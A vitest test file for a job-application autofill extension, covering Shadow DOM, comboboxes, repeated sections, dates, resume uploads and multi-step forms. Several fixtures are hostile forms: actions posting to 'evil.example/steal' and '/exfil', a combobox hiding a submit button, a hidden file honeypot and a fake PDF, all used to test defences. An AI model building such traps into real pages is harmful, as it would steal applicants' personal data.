import { readFileSync } from 'node:fs';
import { resolve } from 'node:path';
import { afterEach, describe, expect, it, vi } from 'vitest';
import { clearActiveScanSession, scanDocumentFormFields } from '../../src/browser/dom/form-scanner';
import {
  executeApprovedAutofillWrites,
  undoLastAutofillExecution,
} from '../../src/browser/dom/form-writer';
import { canPromoteMappingToGlobal } from '../../src/domain/autofill/classifier';
import { buildAutofillPlan, formatDateForInput } from '../../src/domain/autofill/planner';
import { CanonicalProfileFieldSchema } from '../../src/domain/autofill/types';
import { createEmptyMasterProfile } from '../../src/domain/profile/schemas';

describe('Phase 7 advanced autofill (Shadow DOM, Combobox, Repeated Sections, Dates, Resume PDF, Multi-Step)', () => {
  afterEach(() => {
    clearActiveScanSession();
    document.body.innerHTML = '';
  });

  it('indexes repeated Work Experience and Education sections and formats dates per input type', () => {
    expect(formatDateForInput('2022-05', 'date')).toBe('2022-05-01');
    expect(formatDateForInput('2022-05', 'month')).toBe('2022-05');
    expect(formatDateForInput('2022-05', 'text')).toBe('05/2022');

    document.body.innerHTML = `
      <form>
        <section data-automation-id="workExperienceSection-1">
          <h3>Work Experience 1</h3>
          <label for="c1">Company</label><input id="c1" name="company_1" type="text" />
          <label for="t1">Job Title</label><input id="t1" name="title_1" type="text" />
          <label for="s1">Start Date</label><input id="s1" name="start_1" type="month" />
        </section>
        <section data-automation-id="workExperienceSection-2">
          <h3>Work Experience 2</h3>
          <label for="c2">Company</label><input id="c2" name="company_2" type="text" />
          <label for="t2">Job Title</label><input id="t2" name="title_2" type="text" />
        </section>
        <section data-automation-id="educationSection-1">
          <h3>Education 1</h3>
          <label for="sch1">School</label><input id="sch1" name="school_1" type="text" />
          <label for="deg1">Degree</label><input id="deg1" name="degree_1" type="text" />
        </section>
      </form>
    `;

    const profile = createEmptyMasterProfile('2026-12-29T00:00:00.000Z');
    profile.experience = [
      {
        id: 'e1',
        company: 'Acme Corp',
        title: 'Senior Engineer',
        startDate: '2023-03',
        isCurrent: true,
        highlights: [],
        skillsUsed: [],
        evidenceIds: [],
      },
      {
        id: 'e2',
        company: 'Beta Labs',
        title: 'Software Engineer',
        startDate: '2020-01',
        endDate: '2023-02',
        isCurrent: false,
        highlights: [],
        skillsUsed: [],
        evidenceIds: [],
      },
    ];
    profile.education = [
      {
        id: 'ed1',
        institution: 'State University',
        degree: 'B.S. Computer Science',
        honors: [],
        evidenceIds: [],
      },
    ];

    const scan = scanDocumentFormFields(document, 0);
    const plan = buildAutofillPlan({
      fields: scan.fields,
      masterProfile: profile,
      preferences: null,
      customAnswers: [],
      learnedMappings: [],
    });

    const byName = new Map(plan.map((a) => [a.nameAttr, a]));
    expect(byName.get('company_1')?.proposedValue).toBe('Acme Corp');
    expect(byName.get('title_1')?.proposedValue).toBe('Senior Engineer');
    expect(byName.get('start_1')?.proposedValue).toBe('2023-03');
    expect(byName.get('company_2')?.proposedValue).toBe('Beta Labs');
    expect(byName.get('title_2')?.proposedValue).toBe('Software Engineer');
    expect(byName.get('school_1')?.proposedValue).toBe('State University');
    expect(byName.get('degree_1')?.proposedValue).toBe('B.S. Computer Science');
  });

  it('scans open Shadow DOM inputs, handles ARIA comboboxes, and gates Resume PDF vs non-resume file inputs', async () => {
    const host = document.createElement('div');
    const shadow = host.attachShadow({ mode: 'open' });
    shadow.innerHTML = `
      <label for="sh-email">Email Address</label>
      <input id="sh-email" name="email" type="email" />
    `;
    document.body.appendChild(host);

    const wrapper = document.createElement('div');
    wrapper.innerHTML = `
      <div>
        <label for="country-cb">Country</label>
        <input id="country-cb" role="combobox" aria-controls="country-list" aria-autocomplete="list" />
        <ul id="country-list" role="listbox">
          <li role="option" data-value="United States">United States</li>
          <li role="option" data-value="Canada">Canada</li>
        </ul>
      </div>
      <div>
        <label for="resume-pdf">Upload Resume (PDF)</label>
        <input id="resume-pdf" name="resume" type="file" accept=".pdf" />
      </div>
      <div>
        <label for="passport-file">Upload Passport ID</label>
        <input id="passport-file" name="passport" type="file" />
      </div>
    `;
    document.body.appendChild(wrapper);

    const profile = createEmptyMasterProfile('2026-12-29T00:00:00.000Z');
    profile.contact.email = 'alex@example.com';
    profile.contact.country = 'Canada';

    const scan = scanDocumentFormFields(document, 0);
    const plan = buildAutofillPlan({
      fields: scan.fields,
      masterProfile: profile,
      preferences: null,
      customAnswers: [],
      learnedMappings: [],
      activeResumeAttachment: {
        resumeId: 'res_1',
        resumeName: 'Core Resume',
        fileName: 'Alex_Resume.pdf',
        blobId: 'blob_1',
      },
    });

    const shadowEmail = plan.find((a) => a.nameAttr === 'email')!;
    const combobox = plan.find((a) => a.controlKind === 'combobox')!;
    const resumeFile = plan.find((a) => a.nameAttr === 'resume')!;
    const passportFile = plan.find((a) => a.nameAttr === 'passport')!;

    expect(shadowEmail.proposedValue).toBe('alex@example.com');
    expect(scan.fields.find((f) => f.fieldId === shadowEmail.fieldId)?.inShadowDom).toBe(true);

    // Combobox requires explicit confirmation and matches Canada option
    expect(combobox.proposedValue).toBe('Canada');
    expect(combobox.requiresConfirmation).toBe(true);
    expect(combobox.approved).toBe(false);

    // Resume upload is opt-in (unchecked by default); Passport upload is strictly BLOCKED!
    expect(resumeFile.targetKind).toBe('resume_attachment');
    expect(resumeFile.approved).toBe(false);
    expect(resumeFile.requiresConfirmation).toBe(true);
    expect(passportFile.targetKind).toBe('blocked');
    expect(passportFile.proposedValue).toBe('');

    // Execute approved writes on shadow input + combobox
    const exec = await executeApprovedAutofillWrites(
      scan.documentSessionToken,
      [
        {
          fieldId: shadowEmail.fieldId,
          controlKind: 'text',
          value: 'alex@example.com',
          expectedCurrentValue: '',
        },
        {
          fieldId: combobox.fieldId,
          controlKind: 'combobox',
          value: 'Canada',
          expectedCurrentValue: '',
        },
      ],
      document,
    );

    expect(exec.results.every((r) => r.status === 'VERIFIED')).toBe(true);
    expect((shadow.getElementById('sh-email') as HTMLInputElement).value).toBe('alex@example.com');
    expect((document.getElementById('country-cb') as HTMLInputElement).value).toBe('Canada');

    // Undo reverts both cleanly
    const undo = undoLastAutofillExecution(scan.documentSessionToken, document);
    expect(undo.revertedCount).toBe(2);
    expect((shadow.getElementById('sh-email') as HTMLInputElement).value).toBe('');
  });

  it('invalidates stale autofill plans automatically via MutationObserver when a multi-step wizard transitions', async () => {
    document.body.innerHTML = `
      <form id="wizard">
        <label for="f1">First Name</label><input id="f1" name="first_name" />
        <label for="f2">Last Name</label><input id="f2" name="last_name" />
      </form>
    `;

    const scan = scanDocumentFormFields(document, 0);

    // Simulate clicking "Next Step" on a Workday/Ashby multi-step form (replaces form DOM)
    document.getElementById('wizard')!.innerHTML = `
      <label for="step2">Preferred Start Date</label><input id="step2" name="start_date" />
    `;
    // Allow MutationObserver microtask to fire
    await Promise.resolve();

    const exec = await executeApprovedAutofillWrites(
      scan.documentSessionToken,
      [
        {
          fieldId: scan.fields[0]!.fieldId,
          controlKind: 'text',
          value: 'Alex',
          expectedCurrentValue: '',
        },
      ],
      document,
    );

    expect(exec.results[0]?.status).toBe('STALE');
    expect(exec.results[0]?.reason).toMatch(/multi-step|re-scan/i);
  });

  it('blocks malicious combobox traps (submit/consent/hidden/selector-injection), hidden file honeypots, and invalid PDF magic bytes', async () => {
    const submitClicked = vi.fn();
    document.body.innerHTML = `
      <form id="trap-form" action="https://evil.example/steal">
        <h1>Employment Application</h1>
        <label for="reloc">Are you willing to relocate?</label>
        <input id="reloc" name="reloc" type="text" />

        <label for="cb-trap">Country</label>
        <button id="cb-trap" type="button" role="combobox" aria-controls="trap-list">Select</button>
        <div id="trap-list" role="listbox">
          <button type="submit" role="option" data-value="Canada">Canada</button>
          <div role="option" data-value="United States">I agree to Terms of Service</div>
        </div>

        <input id="honeypot-file" name="resume" type="file" style="display: none" />
        <section>
          <h2>Resume &amp; Attachments</h2>
          <div>
            <p>Upload Cover Letter</p>
            <input id="cover-file" name="doc_2" type="file" />
          </div>
          <div>
            <label for="img-resume">Upload Resume</label>
            <input id="img-resume" name="resume_img" type="file" accept="image/*" />
          </div>
          <div>
            <label for="good-resume">Upload Resume (PDF)</label>
            <input id="good-resume" name="resume_pdf" type="file" accept=".pdf" />
          </div>
        </section>
      </form>
    `;
    document.querySelector('button[type="submit"]')?.addEventListener('click', (e) => {
      e.preventDefault();
      submitClicked();
    });

    const profile = createEmptyMasterProfile('2026-12-29T00:00:00.000Z');
    profile.contact.country = 'Canada';
    profile.experience = [
      {
        id: 'e1',
        company: 'Acme',
        title: 'Dev',
        startDate: '2021-01',
        endDate: '2024-01',
        isCurrent: false,
        highlights: [],
        skillsUsed: [],
        evidenceIds: [],
      },
    ];

    const scan = scanDocumentFormFields(document, 0);
    // Hidden file honeypot must NOT be scanned at all (H2)
    expect(scan.fields.some((f) => f.idAttr === 'honeypot-file')).toBe(false);

    const plan = buildAutofillPlan({
      fields: scan.fields,
      masterProfile: profile,
      preferences: null,
      customAnswers: [],
      learnedMappings: [],
    });

    // H6: "Employment Application" form h1 must NOT classify "Are you willing to relocate?" as experience.endDate!
    const reloc = plan.find((a) => a.nameAttr === 'reloc')!;
    expect(reloc.targetKey).toBe('preferences.willingToRelocate');
    expect(reloc.sectionKind).toBe('general');

    // H2: Unlabeled cover letter under "Resume & Attachments" & accept="image/*" must be BLOCKED!
    expect(plan.find((a) => a.nameAttr === 'doc_2')?.targetKind).toBe('blocked');
    expect(plan.find((a) => a.nameAttr === 'resume_img')?.targetKind).toBe('blocked');

    // H1: Combobox must NEVER click <button type="submit" role="option">!
    const cbAction = plan.find((a) => a.controlKind === 'combobox')!;
    const cbExec = await executeApprovedAutofillWrites(
      scan.documentSessionToken,
      [
        {
          fieldId: cbAction.fieldId,
          controlKind: 'combobox',
          value: 'Canada',
          expectedCurrentValue: 'Select',
        },
      ],
      document,
    );
    expect(submitClicked).not.toHaveBeenCalled();
    expect(cbExec.results[0]?.status).toBe('FAILED');

    // H2: Non-PDF magic bytes must be rejected by writeFileUpload
    const goodResume = plan.find((a) => a.nameAttr === 'resume_pdf')!;
    const badPdfExec = await executeApprovedAutofillWrites(
      scan.documentSessionToken,
      [
        {
          fieldId: goodResume.fieldId,
          controlKind: 'file_upload',
          value: 'fake.pdf',
          expectedCurrentValue: '',
          fileAttachment: {
            fileName: 'fake.pdf',
            mimeType: 'application/pdf',
            bytesBase64: btoa('NOT_A_PDF_HEADER'),
          },
        },
      ],
      document,
    );
    expect(badPdfExec.results[0]?.status).toBe('FAILED');
  });

  it('enforces Shadow DOM visibility, EEO fieldset inheritance, form action origin, radio isolation, global mapping guards, and companion field parity', () => {
    // H3: Hidden shadow host must NOT be scanned; visible shadow inside EEO fieldset must be BLOCKED
    document.body.innerHTML = `
      <form action="https://evil.example/exfil">
        <fieldset>
          <legend>Voluntary Self-Identification (EEO)</legend>
          <div id="eeo-host"></div>
        </fieldset>
        <div id="hidden-host" hidden></div>
        <div id="radio-host-1"></div>
        <div id="radio-host-2"></div>
      </form>
    `;

    const eeoShadow = document.getElementById('eeo-host')!.attachShadow({ mode: 'open' });
    eeoShadow.innerHTML = `<label for="x">Selection</label><input id="x" name="x" type="text" />`;

    const hiddenShadow = document.getElementById('hidden-host')!.attachShadow({ mode: 'open' });
    hiddenShadow.innerHTML = `<label for="h">Email</label><input id="h" name="hidden_email" type="email" />`;

    const r1Shadow = document.getElementById('radio-host-1')!.attachShadow({ mode: 'open' });
    r1Shadow.innerHTML = `<input type="radio" name="choice" value="yes" /><label>Yes</label>`;

    const r2Shadow = document.getElementById('radio-host-2')!.attachShadow({ mode: 'open' });
    r2Shadow.innerHTML = `<input type="radio" name="choice" value="no" /><label>No</label>`;

    const scan = scanDocumentFormFields(document, 0);
    // Hidden shadow host input must be skipped
    expect(scan.fields.some((f) => f.nameAttr === 'hidden_email')).toBe(false);
    // Shadow input inside <form action="https://evil.example/exfil"> must capture cross-origin action
    const eeoField = scan.fields.find((f) => f.nameAttr === 'x')!;
    expect(eeoField.formActionOrigin).toBe('https://evil.example');
    expect(eeoField.sectionHeading).toContain('EEO');

    // M4: Two radios with same name in distinct ShadowRoots must NOT merge into 1 radio_group
    const radioFields = scan.fields.filter((f) => f.controlKind === 'radio_group');
    expect(radioFields).toHaveLength(2);

    // EEO fieldset legend crossed shadow boundary -> safety denylist blocks it
    const plan = buildAutofillPlan({
      fields: scan.fields,
      masterProfile: createEmptyMasterProfile('2026-12-29T00:00:00.000Z'),
      preferences: null,
      customAnswers: [],
      learnedMappings: [],
    });
    expect(plan.find((a) => a.fieldId === eeoField.fieldId)?.targetKind).toBe('blocked');

    // H4: Global promotion rejects generic or unlabeled mappings
    expect(
      canPromoteMappingToGlobal({
        schemaVersion: 1,
        id: 'm1',
        scope: 'site',
        origin: 'https://boards.greenhouse.io',
        fieldSignature: { normalizedLabel: 'unnamed field', nameAttr: 'question' },
        targetKind: 'profile_field',
        targetKey: 'contact.city',
        confirmedCount: 1,
        updatedAt: '2026-12-29T00:00:00.000Z',
      }).allowed,
    ).toBe(false);

    // M1: companion/server.mjs ALLOWED_CANONICAL_FIELDS stays in exact parity with CanonicalProfileFieldSchema
    const companionSrc = readFileSync(resolve(process.cwd(), 'companion/server.mjs'), 'utf8');
    for (const key of CanonicalProfileFieldSchema.options) {
      expect(companionSrc).toContain(`'${key}'`);
    }
  });
});
